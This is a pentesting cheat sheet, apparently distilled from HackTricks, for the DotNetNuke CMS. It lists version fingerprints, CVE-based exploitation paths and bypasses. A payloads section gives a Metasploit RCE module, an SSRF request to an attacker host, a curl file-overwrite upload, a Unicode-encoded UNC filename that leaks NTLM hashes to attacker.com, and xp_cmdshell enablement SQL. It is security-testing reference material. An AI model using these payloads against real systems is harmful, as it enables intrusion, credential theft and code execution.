# DotNetNuke (DNN) Pentesting

`network-services-pentesting/pentesting-web/dotnetnuke-dnn.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/dotnetnuke-dnn.md)

> DNN (ASP.NET CMS) exposes a long tail of unauthenticated bugs (cookie-deserialization RCE, SSRF, anonymous CKE upload, NTLM-leak, IP-filter bypass) and trivial admin-to-RCE paths via SQL console and ASPX webshell upload.

## Fire when you see (fingerprints)
- X-DNN HTTP response header discloses platform version
- /Documentation/License.txt present (version fingerprint)
- /Install/Install.aspx?mode=install leaks version on old installs
- /API/PersonaBar/GetStatus returns JSON with dnnVersion (9.x)
- Cookies .DOTNETNUKE (forms auth ticket) and DNNPersonalization (XML/serialized profile)
- Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/ (default CKEditor provider)


## Detection
- Read X-DNN header / License.txt / PersonaBar GetStatus for version
- Probe DNNConnect.CKE Browser path for anonymous upload surface
- Patch-diff image-fetch feature (RemoteContentProxy / DnnImageHandler) for SSRF history (CVE-2017-0929, 2021-40186, 2025-32372)
- For SSRF confirm via Burp Collaborator/Interactsh callbacks, not response body


## Exploitation
- Cookie Deserialization RCE (CVE-2017-9822 & follow-ups, <=9.3.0-RC): crafted DNNPersonalization XML deserialized on every request via 404 handler
- SSRF (CVE-2025-32372, <9.13.8) via /API/RemoteContentProxy?url= coercing arbitrary GET
- Anonymous CKE upload/overwrite (CVE-2025-64095, <10.1.1) via FileUploader.ashx with overrideFiles=1
- NTLM hash leak (CVE-2025-52488) via Unicode-normalized UNC filename forcing outbound SMB
- IP filter bypass (CVE-2025-52487, <10.0.1) via X-Forwarded-For in reverse-proxy setups
- Post-auth: SQL console enabling xp_cmdshell; ASPX webshell upload after adding aspx to Allowable File Extensions


## Escalation
- Cookie deserialization -> SYSTEM/AppPool code exec via .NET gadget chain
- NTLM leak -> Responder/ntlmrelayx relay
- Admin SQL console xp_cmdshell 'whoami' -> OS command exec
- ASPX webshell at /Portals/0/shell.aspx -> code exec as IIS AppPool\<Site>
- Windows privesc: PrintSpoofer/RoguePotato/GodPotato (SeImpersonatePrivilege), SharpEfsPotato


## Bypasses
- Verified Registration leaks {portalId}-{userId} to recover weak DES cookie material (9.1.1-9.2.1)
- GUID userId (9.2.2-9.3.0-RC) -> collect several verification codes for offline key search
- CKE prefix-based alias validation bypass (portal.example.com matches portal.example.com.attacker.tld) for SSRF
- Fullwidth Unicode U+FF3C/U+FF0E normalize to backslash/dot late -> re-introduce \\attacker\share UNC path
- X-Forwarded-For spoof to bypass Host/IP admin filters pre-10.0.1
- Pre-9.13.2 extension-only upload validation (MZ file named .jpg staged in portal store)


## Payloads
```
msf> use exploit/windows/http/dnn_cookie_deserialization_rce
https://TARGET/API/RemoteContentProxy?url=http://VALID-ALIAS.ATTACKER/poc
curl -sk -X POST '.../DNNConnect.CKE/Browser/FileUploader.ashx' -F 'file=@logo.svg;type=image/svg+xml' -F 'portalID=0' -F 'overrideFiles=1' -F 'mode=Default'
filename="%EF%BC%BC%EF%BC%BCattacker%EF%BC%8Ecom%EF%BC%BCshare.jpg"  // => \\attacker.com\share.jpg
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; xp_cmdshell 'whoami';
```


## Tools
- Metasploit exploit/windows/http/dnn_cookie_deserialization_rce (default path /__)
- Responder / ntlmrelayx
- Burp Collaborator / Interactsh
- PrintSpoofer / RoguePotato / GodPotato / SharpEfsPotato


## Notes
- Upgrade target: 10.1.1+; 9.13.8/9.13.9 only closes older SSRF class
- CKE upload usually overwrite/defacement/stored-XSS (images/SVG) not instant ASPX RCE in default config
- Remove InstallWizard.aspx* post-install; block /API/RemoteContentProxy and DNNConnect.CKE/Browser when unused; disable outbound SMB 445/139


## Related
- .NET deserialization ObjectDataProvider/ExpandedWrapper/Json.NET gadgets
- SSRF to cloud metadata
- NTLM relay
